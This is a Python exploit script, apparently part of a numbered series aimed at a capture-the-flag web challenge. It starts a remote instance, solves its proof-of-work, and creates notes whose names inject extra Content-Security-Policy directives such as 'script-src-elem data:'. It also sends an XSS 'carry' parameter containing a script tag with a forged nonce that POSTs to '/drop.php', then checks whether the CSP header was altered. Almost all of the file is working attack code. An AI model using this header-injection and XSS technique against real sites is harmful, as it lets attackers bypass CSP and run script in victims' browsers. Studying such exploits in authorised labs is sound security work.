#!/usr/bin/env python3
from __future__ import annotations

import importlib.util
import json
import re
import time
import urllib.parse
from pathlib import Path


ROOT = Path(__file__).resolve().parent
JSON_OUT = ROOT / "85_remote_midspan_header_oracle.json"
TEXT_OUT = ROOT / "85_remote_midspan_header_oracle.out"


def load(name: str, file: str):
    spec = importlib.util.spec_from_file_location(name, ROOT / file)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot load {file}")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


remote17 = load("remote17", "17_remote_instance_surface_probe.py")
remote19 = load("remote19", "19_remote_start_poll.py")
control84 = load("control84", "84_midspan_nonce_header_control.py")


def chosen_cases() -> list[tuple[str, bytes]]:
    by_label = dict(control84.cases())
    directive = b"A; script-src-elem data:; x"
    return [
        ("control_q32", by_label["control_q32"]),
        ("hdr_valid_len39", by_label["hdr_valid_len39"]),
        ("hdr_zero_len", by_label["hdr_zero_len"]),
        ("hdr_ref_zero", by_label["hdr_ref_zero"]),
        ("hdr_ascii_safe", by_label["hdr_ascii_safe"]),
        ("q32_directive_tail", b"'" * 32 + directive),
        ("q52_directive_tail", b"'" * 52 + directive),
    ]


def start_remote_instance() -> tuple[dict, str]:
    report: dict = {"start_steps": []}
    status, headers, body = remote17.api("/api/pow", "POST", {"challenge": remote17.CHALLENGE}, timeout=20)
    report["pow_response"] = {"status": status, "body": body[:1000], "set_cookie_seen": "Set-Cookie" in headers}
    if status != 200:
        return report, ""
    challenge = json.loads(body)
    sol = remote17.solve_pow(challenge["token"], int(challenge["difficulty_bits"]))
    report["pow_solution"] = {k: sol[k] for k in ["nonce", "attempts", "seconds", "digest_hex"]}
    status, headers, body = remote17.api(
        "/api/instances",
        "POST",
        {"challenge": remote17.CHALLENGE, "pow": {"token": sol["token"], "nonce": sol["nonce"]}},
        timeout=180,
    )
    report["start_response"] = {"status": status, "body": body[:3000]}
    for _ in range(40):
        status_i, _headers_i, raw = remote17.api("/api/instances", "GET", timeout=20)
        try:
            instances = json.loads(raw).get("instances", []) if status_i == 200 else []
        except json.JSONDecodeError:
            instances = []
        report.setdefault("polls", []).append({"status": status_i, "count": len(instances), "raw": raw[:1000]})
        xdd = [
            inst for inst in instances
            if inst.get("challenge_id") == remote17.CHALLENGE or inst.get("challenge") == remote17.CHALLENGE or inst.get("name") == remote17.CHALLENGE
        ]
        if xdd:
            inst = xdd[0]
            report["target_instance"] = inst
            urls = remote17.extract_instance_urls(inst)
            report["urls"] = urls
            web_url = urls.get("web") or urls.get("Web") or next((v for k, v in urls.items() if "review" not in str(k).lower()), "")
            return report, web_url
        time.sleep(2)
    return report, ""


def delete_remote_instance(report: dict) -> None:
    inst = report.get("target_instance") or {}
    instance_id = inst.get("id") or inst.get("instance_id")
    if instance_id:
        status, _headers, body = remote17.api("/api/instances/" + urllib.parse.quote(str(instance_id)), "DELETE", timeout=30)
        report["delete_response"] = {"status": status, "body": body[:1000]}


def main() -> int:
    report: dict = {"cases": []}
    rc = 0
    try:
        start_report, web_url = start_remote_instance()
        report["start"] = start_report
        report["web_url"] = web_url
        if not web_url:
            rc = 1
            return rc
        root_status, root_headers, root_body = remote17.http(web_url.rstrip("/") + "/")
        report["root"] = {
            "status": root_status,
            "csp": root_headers.get("Content-Security-Policy", ""),
            "body_title": re.findall(r"<title>(.*?)</title>", root_body.decode("utf-8", "replace"), re.I | re.S)[:3],
        }
        for idx, (label, name) in enumerate(chosen_cases()):
            loc = remote17.create_note(web_url, name, b"", f"codex85-{idx}")
            if not loc:
                report["cases"].append({"label": label, "draft_failed": True})
                continue
            carry = "<script nonce=\"COD3XSS\">fetch('/drop.php',{method:'POST',body:'codex85'})</script>"
            url = loc + "&" + urllib.parse.urlencode({"carry": carry})
            status, headers, body = remote17.http(url)
            text = body.decode("utf-8", "replace")
            csp = headers.get("Content-Security-Policy", "")
            report["cases"].append(
                {
                    "label": label,
                    "name_len": len(name),
                    "status": status,
                    "csp": csp,
                    "normal_nonce": bool(re.search(r"script-src 'nonce-[0-9a-f]{32}'", csp)),
                    "csp_has_shortnonce": "nonce-COD3XSS" in csp,
                    "csp_has_data_directive": "script-src-elem data:" in csp,
                    "body_len": len(body),
                    "body_has_script": "<script" in text.lower(),
                    "url": url,
                }
            )
    except Exception as exc:
        report["exception"] = {"type": type(exc).__name__, "message": str(exc)}
        rc = 1
    finally:
        try:
            delete_remote_instance(report.get("start", {}))
        except Exception as exc:
            report["delete_exception"] = {"type": type(exc).__name__, "message": str(exc)}
        JSON_OUT.write_text(json.dumps(report, indent=2, sort_keys=True))
        mutated = [
            c for c in report.get("cases", [])
            if c.get("csp_has_shortnonce") or c.get("csp_has_data_directive") or (c.get("status") == 200 and not c.get("normal_nonce"))
        ]
        lines = [
            "# remote midspan header oracle",
            f"web_url={report.get('web_url')}",
            f"pow_status={report.get('start', {}).get('pow_response', {}).get('status')}",
            f"start_status={report.get('start', {}).get('start_response', {}).get('status')}",
            f"case_count={len(report.get('cases', []))} mutated_count={len(mutated)} exception={report.get('exception')}",
            f"delete={report.get('start', {}).get('delete_response')}",
        ]
        for case in report.get("cases", []):
            lines.append(
                f"{case.get('label')}: status={case.get('status')} normal_nonce={case.get('normal_nonce')} "
                f"short={case.get('csp_has_shortnonce')} data_dir={case.get('csp_has_data_directive')} "
                f"body_has_script={case.get('body_has_script')}"
            )
        TEXT_OUT.write_text("\n".join(lines) + "\n")
        print(TEXT_OUT.read_text())
    return rc


if __name__ == "__main__":
    raise SystemExit(main())
